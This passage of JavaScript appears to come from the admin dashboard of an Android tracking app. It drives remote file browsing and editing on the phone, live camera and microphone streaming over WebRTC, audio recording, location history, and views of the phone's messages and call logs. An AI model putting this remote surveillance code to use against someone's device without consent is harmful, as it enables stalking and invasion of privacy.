                setTimeout(refreshDevice, 800);
            })
            .catch(function () { toast('Failed to send file manager command.', false); });
    }
    function fmOpenPath(p) {
        var target = (p || '').trim() || fmState.root || '/storage/emulated/0';
        var input = document.getElementById('fmPathInput');
        if (input) input.value = target;
        fmSend('fs_list', { path: target });
    }
    function renderFileManager(snaps) {
        var body = document.getElementById('fmEntriesBody');
        var warn = document.getElementById('fmAccessWarn');
        if (!body) return;
        var listSnap = snaps && snaps.fs_list && snaps.fs_list.data ? snaps.fs_list : null;
        if (listSnap && listSnap.updated_at !== fmState.lastListAt) {
            fmState.lastListAt = listSnap.updated_at || '';
            var d = listSnap.data || {};
            if (d.path) {
                fmState.path = d.path;
                var input = document.getElementById('fmPathInput');
                if (input && document.activeElement !== input) input.value = d.path;
            }
            if (d.root) fmState.root = d.root;
            fmState.parent = d.parent || '';
            if (warn) {
                if (d.error) {
                    warn.style.display = 'block';
                    warn.textContent = d.error;
                } else if (d.has_all_files_access === false) {
                    warn.style.display = 'block';
                    warn.textContent = 'All files access is not enabled on the phone yet. Enable it in Settings > Special app access > All files access.';
                } else {
                    warn.style.display = 'none';
                }
            }
            var entries = Array.isArray(d.entries) ? d.entries : [];
            if (!entries.length) {
                body.innerHTML = '<tr><td colspan="5" class="trk-muted" style="text-align:center; padding:1.2rem;">' + esc(d.error || 'Folder is empty.') + '</td></tr>';
            } else {
                var html = '';
                entries.forEach(function (it) {
                    var isDir = !!it.is_dir;
                    var p = String(it.path || '');
                    var name = String(it.name || '');
                    var icon = isDir ? '<i class="fas fa-folder" style="color:#f59e0b; margin-right:6px;"></i>' : '<i class="fas fa-file-lines" style="color:#94a3b8; margin-right:6px;"></i>';
                    var actions = '';
                    if (isDir) {
                        actions += '<button type="button" class="trk-btn sm" data-fm-act="open" data-fm-path="' + esc(p) + '"><i class="fas fa-folder-open"></i></button> ';
                    } else {
                        actions += '<button type="button" class="trk-btn sm" data-fm-act="edit" data-fm-path="' + esc(p) + '" title="View / Edit"><i class="fas fa-pen"></i></button> ';
                        actions += '<button type="button" class="trk-btn sm" data-fm-act="dl" data-fm-path="' + esc(p) + '" title="Download"><i class="fas fa-download"></i></button> ';
                    }
                    actions += '<button type="button" class="trk-btn sm" data-fm-act="rename" data-fm-path="' + esc(p) + '" data-fm-name="' + esc(name) + '" title="Rename"><i class="fas fa-i-cursor"></i></button> ';
                    actions += '<button type="button" class="trk-btn sm danger" data-fm-act="delete" data-fm-path="' + esc(p) + '" data-fm-name="' + esc(name) + '" title="Delete"><i class="fas fa-trash"></i></button>';
                    var nameHtml = isDir
                        ? '<a href="#" class="fm-dir-link" data-fm-path="' + esc(p) + '" style="color:#fff; font-weight:600; text-decoration:none;">' + icon + esc(name) + '</a>'
                        : '<span style="color:#e2e8f0;">' + icon + esc(name) + '</span>';
                    html += '<tr><td>' + nameHtml + '</td>' +
                        '<td class="trk-muted">' + (isDir ? 'Folder' : 'File') + '</td>' +
                        '<td>' + (isDir ? '—' : esc(fmtSize(it.size))) + '</td>' +
                        '<td>' + esc(fmtMs(it.modified)) + '</td>' +
                        '<td style="white-space:nowrap; text-align:right;">' + actions + '</td></tr>';
                });
                body.innerHTML = html;
                body.querySelectorAll('.fm-dir-link').forEach(function (a) {
                    a.addEventListener('click', function (e) { e.preventDefault(); fmOpenPath(a.getAttribute('data-fm-path')); });
                });
                body.querySelectorAll('button[data-fm-act]').forEach(function (btn) {
                    btn.addEventListener('click', function () {
                        var act = btn.getAttribute('data-fm-act');
                        var p = btn.getAttribute('data-fm-path') || '';
                        var name = btn.getAttribute('data-fm-name') || '';
                        if (act === 'open') { fmOpenPath(p); }
                        else if (act === 'edit') { fmState.awaitingFile = true; fmSend('fs_read', { path: p }); }
                        else if (act === 'dl') { fmSend('file_download', { path: p, file_id: 0, mime: '' }); }
                        else if (act === 'rename') {
                            var nn = prompt('New name for "' + name + '":', name);
                            if (nn && nn.trim() && nn.trim() !== name) fmSend('fs_rename', { path: p, new_name: nn.trim() });
                        } else if (act === 'delete') {
                            if (confirm('Permanently delete "' + name + '" from device?')) fmSend('fs_delete', { path: p });
                        }
                    });
                });
            }
        }
        var fileSnap = snaps && snaps.fs_file && snaps.fs_file.data ? snaps.fs_file : null;
        if (fileSnap && fileSnap.updated_at !== fmState.lastFileAt && fmState.awaitingFile) {
            fmState.lastFileAt = fileSnap.updated_at || '';
            fmState.awaitingFile = false;
            var fd = fileSnap.data || {};
            if (fd.error) { toast(fd.error, false); return; }
            var wrap = document.getElementById('fmEditorWrap');
            var ep = document.getElementById('fmEditorPath');
            var ec = document.getElementById('fmEditorContent');
            var et = document.getElementById('fmEditorTitle');
            if (wrap && ep && ec) {
                if (et) et.textContent = 'Edit: ' + (fd.name || fd.path || '');
                ep.value = fd.path || '';
                ec.value = fd.content != null ? String(fd.content) : '';
                wrap.style.display = 'block';
            }
        }
    }
    (function initFileManager() {
        var openBtn = document.getElementById('fmOpenBtn');
        var homeBtn = document.getElementById('fmHomeBtn');
        var upBtn = document.getElementById('fmUpBtn');
        var newFolderBtn = document.getElementById('fmNewFolderBtn');
        var newFileBtn = document.getElementById('fmNewFileBtn');
        var pathInput = document.getElementById('fmPathInput');
        var closeBtn = document.getElementById('fmEditorCloseBtn');
        var saveBtn = document.getElementById('fmEditorSaveBtn');
        if (!openBtn) return;
        openBtn.addEventListener('click', function () { fmOpenPath(pathInput ? pathInput.value : ''); });
        if (homeBtn) homeBtn.addEventListener('click', function () { fmOpenPath(fmState.root || '/storage/emulated/0'); });
        if (upBtn) upBtn.addEventListener('click', function () {
            if (fmState.parent) fmOpenPath(fmState.parent);
            else fmOpenPath(fmState.root || '/storage/emulated/0');
        });
        if (newFolderBtn) newFolderBtn.addEventListener('click', function () {
            var name = prompt('New folder name:');
            if (!name || !name.trim()) return;
            var base = (pathInput ? pathInput.value : fmState.path).replace(/\/+$/, '');
            fmSend('fs_mkdir', { path: base + '/' + name.trim() });
        });
        if (newFileBtn) newFileBtn.addEventListener('click', function () {
            var name = prompt('New file name (e.g. notes.txt):');
            if (!name || !name.trim()) return;
            var base = (pathInput ? pathInput.value : fmState.path).replace(/\/+$/, '');
            var wrap = document.getElementById('fmEditorWrap');
            var ep = document.getElementById('fmEditorPath');
            var ec = document.getElementById('fmEditorContent');
            var et = document.getElementById('fmEditorTitle');
            if (wrap && ep && ec) {
                if (et) et.textContent = 'New File';
                ep.value = base + '/' + name.trim();
                ec.value = '';
                wrap.style.display = 'block';
            }
        });
        if (closeBtn) closeBtn.addEventListener('click', function () {
            var wrap = document.getElementById('fmEditorWrap');
            if (wrap) wrap.style.display = 'none';
        });
        if (saveBtn) saveBtn.addEventListener('click', function () {
            var ep = document.getElementById('fmEditorPath');
            var ec = document.getElementById('fmEditorContent');
            if (!ep || !ep.value.trim()) { toast('File path is required.', false); return; }
            fmSend('fs_write', { path: ep.value.trim(), content: ec ? ec.value : '' });
        });
        var tabF = document.getElementById('fmTabFoldersBtn');
        var tabM = document.getElementById('fmTabMediaBtn');
        var paneF = document.getElementById('fmFoldersPane');
        var paneM = document.getElementById('fmMediaPane');
        var syncBtn = document.getElementById('fmSyncMediaBtn');
        if (tabF && tabM && paneF && paneM) {
            tabF.addEventListener('click', function () {
                paneF.style.display = ''; paneM.style.display = 'none';
                tabF.classList.add('primary'); tabM.classList.remove('primary');
            });
            tabM.addEventListener('click', function () {
                paneF.style.display = 'none'; paneM.style.display = '';
                tabM.classList.add('primary'); tabF.classList.remove('primary');
            });
        }
        if (syncBtn) syncBtn.addEventListener('click', function () { fmSend('files', {}); });
    })();

    // ---- WebRTC Live Stream (Signaling + Viewer) ----
    (function initWebRtcViewer() {
        var startBtn = document.getElementById('rtcStartBtn');
        var stopBtn = document.getElementById('rtcStopBtn');
        var fullBtn = document.getElementById('rtcFullBtn');
        var srcSel = document.getElementById('rtcSourceSel');
        var videoEl = document.getElementById('rtcVideo');
        var badge = document.getElementById('rtcStatusBadge');
        if (!startBtn || !videoEl) return;

        var pc = null, pollTimer = null, connectTimer = null, lastSigId = 0, active = false, offerSent = false, pendingLocalIce = [];
        function setStatus(txt, cls) {
            if (!badge) return;
            badge.textContent = txt;
            badge.className = 'trk-badge ' + (cls || 'neutral');
        }
        function pushSignal(type, payload) {
            return fetch(ADMIN_URL + '/tracker/device/' + DEVICE_ID + '/webrtc/signal', {
                method: 'POST',
                credentials: 'same-origin',
                headers: { 'Content-Type': 'application/json', 'Accept': 'application/json', 'X-CSRF-TOKEN': trkCsrfToken() },
                body: JSON.stringify({ signal_type: type, payload: payload || {} })
            }).then(function (r) {
                return r.json().catch(function () { return { success: r.ok }; }).then(function (j) {
                    if (!r.ok || (j && j.success === false)) {
                        throw new Error((j && j.message) ? j.message : ('Signaling HTTP ' + r.status));
                    }
                    return j;
                });
            });
        }
        function cleanup(sendStop, statusTxt, statusCls) {
            active = false;
            offerSent = false;
            pendingLocalIce = [];
            if (pollTimer) { clearInterval(pollTimer); pollTimer = null; }
            if (connectTimer) { clearTimeout(connectTimer); connectTimer = null; }
            if (pc) { try { pc.close(); } catch (e) {} pc = null; }
            videoEl.srcObject = null;
            videoEl.poster = '';
            startBtn.disabled = false;
            if (stopBtn) stopBtn.disabled = true;
            setStatus(statusTxt || 'Idle', statusCls || 'offline');
            if (sendStop) {
                pushSignal('stop', {}).catch(function () {});
                fmSend('webrtc_stop', {});
            }
        }
        function pollSignals() {
            if (!active || !pc) return;
            fetch(ADMIN_URL + '/tracker/device/' + DEVICE_ID + '/webrtc/signals?after=' + lastSigId, {
                headers: { 'Accept': 'application/json' },
                credentials: 'same-origin'
            })
                .then(function (r) { if (!r.ok) return null; return r.json(); })
                .then(function (res) {
                    if (!res || !res.success || !Array.isArray(res.signals)) return;
                    res.signals.forEach(function (sig) {
                        if (Number(sig.id) > lastSigId) lastSigId = Number(sig.id);
                        if (!pc) return;
                        if (sig.signal_type === 'answer' && sig.payload) {
                            pc.setRemoteDescription(new RTCSessionDescription(sig.payload)).catch(function () {});
                        } else if (sig.signal_type === 'ice' && sig.payload) {
                            pc.addIceCandidate(new RTCIceCandidate(sig.payload)).catch(function () {});
                        } else if (sig.signal_type === 'stop') {
                            cleanup(false);
                        }
                    });
                })
                .catch(function () {});
        }
        startBtn.addEventListener('click', function () {
            if (typeof RTCPeerConnection === 'undefined') {
                toast('WebRTC is not supported in this browser.', false);
                return;
            }
            var selectedSource = srcSel ? srcSel.value : 'camera_front';
            cleanup(false);
            active = true;
            lastSigId = 0;
            startBtn.disabled = true;
            if (stopBtn) stopBtn.disabled = false;
            setStatus('Connecting...', 'sent');

            pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:stun.l.google.com:19302' }] });
            pc.ontrack = function (ev) {
                if (connectTimer) { clearTimeout(connectTimer); connectTimer = null; }
                var stream = (ev.streams && ev.streams[0]) ? ev.streams[0] : (ev.track ? new MediaStream([ev.track]) : null);
                if (stream) {
                    videoEl.srcObject = stream;
                    videoEl.muted = false;
                    var playPromise = videoEl.play();
                    if (playPromise && typeof playPromise.catch === 'function') {
                        playPromise.catch(function () {});
                    }
                    setStatus(selectedSource === 'audio' ? 'Live (Audio)' : 'Live', 'online');
                }
            };
            pc.onicecandidate = function (ev) {
                if (!ev.candidate) return;
                var payload = ev.candidate.toJSON ? ev.candidate.toJSON() : ev.candidate;
                if (offerSent) {
                    pushSignal('ice', payload).catch(function () {});
                } else {
                    pendingLocalIce.push(payload);
                }
            };
            pc.onconnectionstatechange = function () {
                if (!pc) return;
                if (pc.connectionState === 'connected') {
                    if (connectTimer) { clearTimeout(connectTimer); connectTimer = null; }
                    setStatus(selectedSource === 'audio' ? 'Live (Audio)' : 'Live', 'online');
                } else if (pc.connectionState === 'failed' || pc.connectionState === 'disconnected') {
                    setStatus(pc.connectionState, 'danger');
                }
            };
            if (selectedSource !== 'audio') {
                pc.addTransceiver('video', { direction: 'recvonly' });
            }
            pc.addTransceiver('audio', { direction: 'recvonly' });
            pc.createOffer()
                .then(function (offer) { return pc.setLocalDescription(offer).then(function () { return offer; }); })
                .then(function (offer) {
                    return pushSignal('offer', { type: offer.type, sdp: offer.sdp }).then(function () {
                        offerSent = true;
                        while (pendingLocalIce.length) {
                            pushSignal('ice', pendingLocalIce.shift()).catch(function () {});
                        }
                        fmSend('webrtc_start', { source: selectedSource });
                        pollTimer = setInterval(pollSignals, 1500);
                        connectTimer = setTimeout(function () {
                            if (active && (!videoEl.srcObject)) {
                                toast('WebRTC timed out: device did not answer within 30s (ensure APK v1.5.0+ is online).', false);
                                cleanup(false, 'Timed out', 'danger');
                            }
                        }, 30000);
                    });
                })
                .catch(function (err) {
                    toast('Failed to start WebRTC: ' + ((err && err.message) ? err.message : 'offer error'), false);
                    cleanup(false);
                });
        });
        if (stopBtn) stopBtn.addEventListener('click', function () { cleanup(true); });
        if (fullBtn) fullBtn.addEventListener('click', function () {
            if (videoEl.requestFullscreen) videoEl.requestFullscreen();
        });
    })();

    // ---- Audio Recording ----
    var audioListHash = '';
    function renderAudioList(media) {
        var box = document.getElementById('trkAudioList');
        if (!box) return;
        var clips = (media || []).filter(function (m) { return String(m.media_type || '') === 'audio'; });
        var h = clips.map(function (c) { return c.id; }).join(',');
        if (h === audioListHash) return;
        audioListHash = h;
        if (!clips.length) {
            box.innerHTML = '<div class="trk-muted" style="font-size:0.78rem;">No audio recordings yet.</div>';
            return;
        }
        var html = '';
        clips.forEach(function (c) {
            html += '<div style="display:flex; flex-wrap:wrap; align-items:center; gap:0.6rem; padding:0.55rem; border-radius:8px; background:rgba(15,23,42,0.7); border:1px solid rgba(148,163,184,0.16);">' +
                '<div style="font-size:0.76rem; color:#cbd5e1; min-width:130px;">' + esc(fmtDate(c.created_at)) + '<div class="trk-sub">' + esc(fmtSize(c.file_size)) + '</div></div>' +
                '<audio controls preload="none" src="' + esc(c.url) + '" style="flex:1; min-width:200px; height:34px;"></audio>' +
                '<a href="' + esc(c.url) + '" download class="trk-btn sm" title="Download"><i class="fas fa-download"></i></a>' +
                '</div>';
        });
        box.innerHTML = html;
    }
    (function initAudioRecorder() {
        var btn = document.getElementById('audioRecBtn');
        var sel = document.getElementById('audioDurSel');
        if (!btn) return;
        btn.addEventListener('click', function () {
            var dur = Number((sel && sel.value) || 15);
            fmSend('record_audio', { duration: dur });
        });
    })();

    // ---- Battery, Storage & Network Analytics ----
    function renderAnalytics(list) {
        list = Array.isArray(list) ? list : [];
        var last = list.length ? list[list.length - 1] : null;
        var batEl = document.getElementById('anaBattery');
        var stEl = document.getElementById('anaStorage');
        var netEl = document.getElementById('anaNetwork');
        var ipEl = document.getElementById('anaIp');
        var bars = document.getElementById('anaBatteryBars');
        var body = document.getElementById('anaHistoryBody');
        if (last) {
            if (batEl) batEl.textContent = (last.battery != null ? last.battery + '%' : '—') + (last.charging ? ' (Charging)' : '');
            if (stEl) {
                if (last.storage_total_mb > 0) {
                    var freeGb = (Number(last.storage_free_mb || 0) / 1024).toFixed(1);
                    var totGb = (Number(last.storage_total_mb || 0) / 1024).toFixed(1);
                    stEl.textContent = (last.storage_used_pct != null ? last.storage_used_pct + '% ' : '') + '(' + freeGb + '/' + totGb + ' GB free)';
                } else {
                    stEl.textContent = '—';
                }
            }
            if (netEl) netEl.textContent = last.network || 'Unknown';
            if (ipEl) ipEl.textContent = last.ip || '—';
        }
        if (bars) {
            if (!list.length) {
                bars.innerHTML = '<span class="trk-muted" style="font-size:0.74rem; margin:auto;">No telemetry yet</span>';
            } else {
                var bh = '';
                list.forEach(function (it) {
                    var pct = it.battery != null ? Math.max(4, Math.min(100, Number(it.battery))) : 4;
                    var col = pct <= 20 ? '#ef4444' : (it.charging ? '#10b981' : '#6366f1');
                    bh += '<div title="' + esc((it.battery != null ? it.battery + '%' : '—') + ' · ' + fmtDate(it.at)) + '" style="flex:1; min-width:3px; height:' + pct + '%; background:' + col + '; border-radius:2px 2px 0 0;"></div>';
                });
                bars.innerHTML = bh;
            }
        }
        if (body) {
            if (!list.length) {
                body.innerHTML = '<tr><td colspan="5" class="trk-muted" style="text-align:center; padding:1rem;">Waiting for heartbeat telemetry...</td></tr>';
            } else {
                var th = '';
                list.slice().reverse().slice(0, 15).forEach(function (it) {
                    th += '<tr><td>' + esc(fmtDate(it.at)) + '</td>' +
                        '<td>' + (it.battery != null ? it.battery + '%' : '—') + (it.charging ? ' ⚡' : '') + '</td>' +
                        '<td>' + esc(it.network || '—') + '</td>' +
                        '<td style="font-family:monospace; font-size:0.74rem;">' + esc(it.ip || '—') + '</td>' +
                        '<td>' + (it.storage_used_pct != null ? it.storage_used_pct + '%' : '—') + '</td></tr>';
                });
                body.innerHTML = th;
            }
        }
    }
    renderAnalytics(<?php echo json_encode($telemetry ?? []); ?>);

    // ---- 6-Tab Dashboard Redesign Controller ----
    (function initDashboardTabs() {
        var nav = document.getElementById('trkDashTabs');
        if (!nav) return;

        var groups = {
            overview: ['trkMapCard', 'trkAnalyticsCard'],
            live: ['trkLiveCard', 'trkWebRtcCard', 'trkAudioCard', 'trkMediaCard'],
            data: ['trkDataCard', 'trkSnapCard'],
            files: ['trkFileManagerCard'],
            rules: ['trkGeofenceCard', 'trkAppRulesCard', 'trkScheduleCard', 'trkLostModeCard', 'trkAlertsCard', 'trkSmsCmdCard'],
            logs: ['trkLocHistoryCard', 'trkActivityCard']
        };

        // Also include the sibling device details card inside Overview and Action Log inside Logs
        var mapCard = document.getElementById('trkMapCard');
        var mapGrid = mapCard ? mapCard.parentElement : null;
        var locHist = document.getElementById('trkLocHistoryCard');
        var logsGrid = locHist ? locHist.parentElement : null;
        var allMainCards = [];
        document.querySelectorAll('.trk-manage-main > .trk-card, .trk-manage-main > .trk-grid-2 > .trk-card').forEach(function (el) {
            allMainCards.push(el);
        });

        function tabForElement(el) {
            if (!el) return 'overview';
            var id = el.id || '';
            for (var k in groups) {
                if (groups[k].indexOf(id) >= 0) return k;
            }
            var h = (el.querySelector('h3') ? el.querySelector('h3').textContent : '').toLowerCase();
            if (h.indexOf('device details') >= 0) return 'overview';
            if (h.indexOf('phone data') >= 0) return 'data';
            if (h.indexOf('action log') >= 0 || h.indexOf('recent activity') >= 0) return 'logs';
            if (h.indexOf('gallery') >= 0 || h.indexOf('media') >= 0 || h.indexOf('picture') >= 0) return 'live';
            return 'overview';
        }

        function setDashTab(tab) {
            if (!groups[tab]) tab = 'overview';
            nav.querySelectorAll('.trk-dash-tab').forEach(function (b) {
                b.classList.toggle('active', b.getAttribute('data-dash') === tab);
            });
            allMainCards.forEach(function (card) {
                var owner = tabForElement(card);
                card.classList.toggle('trk-dash-hidden', owner !== tab);
            });
            var fullWidthCards = ['trkFileManagerCard', 'trkGeofenceCard', 'trkScheduleCard', 'trkAnalyticsCard', 'trkWebRtcCard', 'trkLiveCard', 'trkMediaCard'];
            document.querySelectorAll('.trk-manage-main > .trk-grid-2').forEach(function (grid) {
                var visible = [];
                grid.querySelectorAll(':scope > .trk-card').forEach(function (c) {
                    if (!c.classList.contains('trk-dash-hidden')) {
                        visible.push(c);
                        c.classList.toggle('trk-span-full', fullWidthCards.indexOf(c.id) >= 0);
                    } else {
                        c.classList.remove('trk-span-full');
                    }
                });
                grid.classList.toggle('trk-dash-hidden', visible.length === 0);
                grid.classList.toggle('trk-grid-single', visible.length === 1);
                if (visible.length === 1) {
                    visible[0].classList.add('trk-span-full');
                }
            });
            try { localStorage.setItem('trk_dash_tab', tab); } catch (e) {}
            if (tab === 'overview' && typeof map !== 'undefined' && map && map.invalidateSize) {
                setTimeout(function () { map.invalidateSize(); }, 80);
            }
        }

        nav.querySelectorAll('.trk-dash-tab').forEach(function (btn) {
            btn.addEventListener('click', function () {
                setDashTab(btn.getAttribute('data-dash'));
            });
        });

        // Auto-switch dashboard tab when sidebar buttons trigger scroll or snap-tab
        document.querySelectorAll('[data-menu-action="scroll"], [data-menu-action="tab"], [data-menu-action="chat"]').forEach(function (btn) {
            btn.addEventListener('click', function () {
                var act = btn.getAttribute('data-menu-action');
                var target = btn.getAttribute('data-target') || '';
                if (act === 'tab' || act === 'chat') {
                    setDashTab('data');
                } else if (act === 'scroll' && target) {
                    var el = document.getElementById(target);
                    if (el) setDashTab(tabForElement(el));
                }
            });
        });

        var saved = 'overview';
        try { saved = localStorage.getItem('trk_dash_tab') || 'overview'; } catch (e) {}
        setDashTab(saved);
    })();
    function updateMap(device) {
        var empty = document.getElementById('trackerMapEmpty');
        var link = document.getElementById('devMapLink');
        var coordsEl = document.getElementById('devCoords');
        var timeEl = document.getElementById('devLocTime');
        if (device.last_lat != null && device.last_lng != null) {
            var lat = Number(device.last_lat), lng = Number(device.last_lng);
            lastDeviceLatLng = [lat, lng];
            if (empty) empty.style.display = 'none';
            if (coordsEl) coordsEl.textContent = lat.toFixed(6) + ', ' + lng.toFixed(6);
            if (timeEl) timeEl.textContent = device.last_location_at ? 'Updated ' + timeAgo(device.last_location_at) : '';
            if (link) {
                link.href = 'https://www.google.com/maps?q=' + lat + ',' + lng;
                link.style.display = 'inline-flex';
            }
            if (map) {
                if (!marker) {
                    marker = L.marker([lat, lng]).addTo(map);
                    circle = L.circle([lat, lng], { radius: Math.max(15, Number(device.last_accuracy || 25)), color: '#6366f1', fillColor: '#6366f1', fillOpacity: 0.15, weight: 1 }).addTo(map);
                    map.setView([lat, lng], 15);
                } else {
                    marker.setLatLng([lat, lng]);
                    circle.setLatLng([lat, lng]);
                    circle.setRadius(Math.max(15, Number(device.last_accuracy || 25)));
                }
            }
        } else {
            if (empty) empty.style.display = 'flex';
            if (link) link.style.display = 'none';
            if (coordsEl) coordsEl.textContent = '—';
            if (timeEl) timeEl.textContent = '';
        }
    }

    // ---- Renderers ----
    function renderDevice(data) {
        var d = data.device;
        if (!d) return;
        var title = document.getElementById('devTitle');
        var sub = document.getElementById('devSubtitle');
        if (title) title.textContent = d.name || 'Android Device';
        if (sub) sub.textContent = (((d.manufacturer || '') + ' ' + (d.model || '')).trim() || 'Unknown model') + (d.android_version ? ' · Android ' + d.android_version : '');
        var badge = document.getElementById('devOnlineBadge');
        if (badge) {
            badge.className = 'trk-badge ' + (d.online ? 'online' : 'offline');
            badge.innerHTML = '<span class="trk-dot"></span>' + (d.online ? 'Online' : 'Offline');
        }
        var bat = document.getElementById('devBatteryBadge');
        if (bat) bat.innerHTML = '<i class="fas fa-battery-three-quarters"></i> ' + (d.battery != null ? d.battery + '%' : 'Battery —');
        var ls = document.getElementById('infoLastSeen');
        if (ls) ls.textContent = fmtDate(d.last_seen_at);
        var andr = document.getElementById('infoAndroid');
        if (andr) andr.textContent = (d.android_version || '—') + (d.sdk_int ? ' (SDK ' + d.sdk_int + ')' : '');
        var appv = document.getElementById('infoApp');
        if (appv) appv.textContent = d.app_version || '—';
        var owner = document.getElementById('infoOwner');
        if (owner) owner.innerHTML = d.is_device_owner ? '<span class="trk-badge online">Yes</span>' : '<span class="trk-badge offline">No</span>';
        var adm = document.getElementById('infoAdmin');
        if (adm) adm.innerHTML = d.is_admin_active ? '<span class="trk-badge online">Active</span>' : '<span class="trk-badge offline">Inactive</span>';
        updateMap(d);

        // Locations
        var locBody = document.getElementById('trkLocationsBody');
        if (locBody) {
            if (!data.locations || !data.locations.length) {
                locBody.innerHTML = '<tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">No location history yet.</td></tr>';
            } else {
                var lh = '';
                data.locations.forEach(function (l) {
                    lh += '<tr><td>' + esc(fmtDate(l.created_at)) + '</td>' +
                        '<td><a href="https://www.google.com/maps?q=' + encodeURIComponent(l.lat + ',' + l.lng) + '" target="_blank" rel="noopener" style="color:var(--primary-light); text-decoration:none;">' + Number(l.lat).toFixed(5) + ', ' + Number(l.lng).toFixed(5) + '</a></td>' +
                        '<td>' + (l.accuracy != null ? Math.round(l.accuracy) + ' m' : '—') + '</td>' +
                        '<td>' + esc(l.provider || '—') + '</td></tr>';
                });
                locBody.innerHTML = lh;
            }
        }

        // Commands
        var cmdBody = document.getElementById('trkCommandsBody');
        if (cmdBody) {
            if (!data.commands || !data.commands.length) {
                cmdBody.innerHTML = '<tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">No actions yet.</td></tr>';
            } else {
                var ch = '';
                data.commands.forEach(function (c) {
                    ch += '<tr><td>' + esc(fmtDate(c.created_at)) + '</td>' +
                        '<td><strong style="color:#fff;">' + esc(c.label || c.command) + '</strong></td>' +
                        '<td><span class="trk-badge ' + esc(c.status) + '">' + esc(c.status.charAt(0).toUpperCase() + c.status.slice(1)) + '</span></td>' +
                        '<td class="trk-result-cell">' + esc(c.result || '—') + '</td></tr>';
                });
                cmdBody.innerHTML = ch;
            }
        }

        // Media
        var grid = document.getElementById('trkMediaGrid');
        var countEl = document.getElementById('mediaCount');
        if (countEl) countEl.textContent = '(' + ((data.media || []).length) + ')';
        if (grid) {
            if (!data.media || !data.media.length) {
                grid.innerHTML = '<div class="trk-empty" style="grid-column:1/-1; padding:1.4rem 0.5rem;"><i class="fas fa-camera"></i>No photos, gallery images or screenshots yet. Tap Sync Gallery, Camera or Screenshot in Live Controls.</div>';
            } else {
                var mh = '';
                data.media.forEach(function (m) {
                    var isVid = String(m.mime_type || '').toLowerCase().indexOf('video/') === 0 || /\.(mp4|3gp|webm|mov)$/i.test(String(m.file_path || m.url || ''));
                    var mIcon = isVid ? 'fa-video' : (m.media_type === 'screenshot' ? 'fa-crop-simple' : (m.media_type === 'gallery' ? 'fa-images' : 'fa-camera'));
                    var isSel = selectedMediaIds.has(String(m.id));
                    var mediaBody = isVid
                        ? '<video src="' + esc(m.url) + '" controls preload="metadata" style="width:100%; height:120px; object-fit:cover; display:block; background:#000;"></video>'
                        : '<a href="' + esc(m.url) + '" target="_blank" rel="noopener"><img src="' + esc(m.url) + '" alt="' + esc(m.media_type) + '" loading="lazy"></a>';
                    mh += '<div class="trk-media-item' + (isSel ? ' selected' : '') + '" data-media-id="' + m.id + '">' +
                        '<label class="trk-media-check" title="Mark to save/download"><input type="checkbox" data-media-select="' + m.id + '"' + (isSel ? ' checked' : '') + '></label>' +
                        mediaBody +
                        '<div class="trk-media-meta"><span><i class="fas ' + mIcon + '"></i> ' + esc(isVid ? 'Video' : (m.media_type.charAt(0).toUpperCase() + m.media_type.slice(1))) + ' · ' + esc(timeAgo(m.created_at)) + '</span>' +
                        '<button type="button" class="trk-media-del" data-media-delete="' + m.id + '" title="Delete media"><i class="fas fa-trash"></i></button></div></div>';
                });
                grid.innerHTML = mh;
                syncMediaSelectionUi();
            }
        }

        // Live screen
        var live = data.live || null;
        var liveImg = document.getElementById('trkLiveImg');
        var liveEmpty = document.getElementById('trkLiveEmpty');
        var liveState = document.getElementById('trkLiveState');
        if (liveImg && liveEmpty) {
            if (live && live.url) {
                var liveId = String(live.id);
                if (liveImg.getAttribute('data-live-id') !== liveId) {
                    liveImg.setAttribute('data-live-id', liveId);
                    liveImg.src = live.url + (live.url.indexOf('?') >= 0 ? '&' : '?') + 't=' + encodeURIComponent(live.created_at || Date.now());
                }
                liveImg.style.display = 'block';
                liveEmpty.style.display = 'none';
                if (liveState) {
                    var ageSec = live.created_at ? Math.max(0, Math.floor((Date.now() - new Date(String(live.created_at).replace(' ', 'T')).getTime()) / 1000)) : 999;
                    if (ageSec <= 12) {
                        liveState.className = 'trk-badge online';
                        liveState.innerHTML = '<span class="trk-dot"></span>Live · ' + esc(timeAgo(live.created_at));
                    } else {
                        liveState.className = 'trk-badge pending';
                        liveState.innerHTML = '<span class="trk-dot"></span>Last frame · ' + esc(timeAgo(live.created_at));
                    }
                }
            } else {
                liveImg.style.display = 'none';
                liveEmpty.style.display = 'flex';
                if (liveState) {
                    liveState.className = 'trk-badge offline';
                    liveState.textContent = 'Waiting for phone';
                }
            }
        }

        // Snapshots (Messages / Call Logs / Apps)
        renderSnapshots(data.snapshots || {});
        if (Array.isArray(data.geofences)) {
            renderGeofencesOnMap(data.geofences);
        }
        if (typeof renderFileManager === 'function') {
            renderFileManager(data.snapshots || {});
        }
        if (typeof renderAudioList === 'function') {
            renderAudioList(data.media || []);
        }
        if (typeof renderAnalytics === 'function') {
            renderAnalytics(data.telemetry || []);
        }

        // Events
        var evBody = document.getElementById('trkEventsBody');
        if (evBody) {
            if (!data.events || !data.events.length) {
                evBody.innerHTML = '<tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">No activity yet.</td></tr>';
            } else {
                var eh = '';
                data.events.forEach(function (ev) {
                    eh += '<tr><td>' + esc(fmtDate(ev.created_at)) + '</td><td><span class="trk-badge neutral">' + esc(ev.event_type) + '</span></td><td>' + esc(ev.message || '—') + '</td><td class="trk-muted">' + esc(ev.ip_address || '—') + '</td></tr>';
                });
                evBody.innerHTML = eh;
            }
        }
    }

    var polling = false;
    function refreshDevice() {
        if (polling) return;
        polling = true;
        fetch(ADMIN_URL + '/tracker/device/' + DEVICE_ID, { headers: { 'Accept': 'application/json' }, credentials: 'same-origin' })
            .then(function (r) { return r.json(); })
            .then(function (d) { if (d && d.success) renderDevice(d); })
            .catch(function () {})
            .finally(function () { polling = false; });
    }

    // ---- Live watch heartbeat: tells the server the admin page is open, so the phone streams live ----
    var watchTimer = null;
    var watchActive = false;
    function trkCsrfToken() {
        var meta = document.querySelector('meta[name="csrf-token"]');
        if (meta && meta.getAttribute('content')) return meta.getAttribute('content');
        var m = document.cookie.match(/(?:^|;\s*)csrf_cookie_name=([^;]+)/);
        return m ? decodeURIComponent(m[1]) : '';
    }
    window.trkFileAction = function (cmd, fileId, path, mime, name) {
        if (cmd === 'file_delete' && !confirm('Delete "' + (name || 'this file') + '" from the device?')) return;
        fetch(ADMIN_URL + '/tracker/command', {
            method: 'POST',
            credentials: 'same-origin',
